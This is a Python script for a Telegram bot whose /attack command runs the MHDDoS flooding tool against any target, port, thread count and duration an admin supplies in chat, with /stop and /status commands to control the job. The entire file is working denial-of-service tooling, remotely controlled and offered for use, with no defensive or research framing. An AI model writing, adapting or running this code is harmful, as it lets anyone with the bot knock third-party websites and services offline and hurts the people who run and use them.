#!/usr/bin/env python3
import subprocess
from telegram.ext import Updater, CommandHandler

TOKEN = "YOUR_TELEGRAM_BOT_TOKEN"
ADMIN_ID = 123456789
MHDDOS = "/root/MHDDoS/start.py"

proc = None


def is_admin(update):
    return update.effective_user.id == ADMIN_ID


def start(update, context):
    update.message.reply_text(
        "Commands:\n"
        "/attack <METHOD> <target> <port> <threads> <duration>\n"
        "/stop\n"
        "/status"
    )


def attack(update, context):
    global proc
    if not is_admin(update):
        return
    if proc and proc.poll() is None:
        update.message.reply_text("Already running. Use /stop first.")
        return

    args = context.args
    if len(args) < 5:
        update.message.reply_text("Usage: /attack <METHOD> <target> <port> <threads> <duration>")
        return

    method, target, port, threads, duration = args[0].upper(), args[1], args[2], args[3], args[4]
    cmd = ["python3", MHDDOS, method, target, str(port), str(threads), str(duration)]

    try:
        proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
        update.message.reply_text(
            f"Started {method} on {target}:{port}\nthreads={threads} duration={duration}s\nPID={proc.pid}"
        )
    except Exception as e:
        update.message.reply_text(f"Error: {e}")


def stop(update, context):
    global proc
    if not is_admin(update):
        return
    if proc and proc.poll() is None:
        proc.terminate()
        try:
            proc.wait(timeout=5)
        except subprocess.TimeoutExpired:
            proc.kill()
        update.message.reply_text("Stopped.")
    else:
        update.message.reply_text("Nothing running.")


def status(update, context):
    if proc and proc.poll() is None:
        update.message.reply_text(f"Running. PID={proc.pid}")
    else:
        update.message.reply_text("Idle.")


def main():
    updater = Updater(TOKEN, use_context=True)
    dp = updater.dispatcher
    dp.add_handler(CommandHandler("start", start))
    dp.add_handler(CommandHandler("attack", attack))
    dp.add_handler(CommandHandler("stop", stop))
    dp.add_handler(CommandHandler("status", status))
    updater.start_polling()
    updater.idle()


if __name__ == "__main__":
    main()
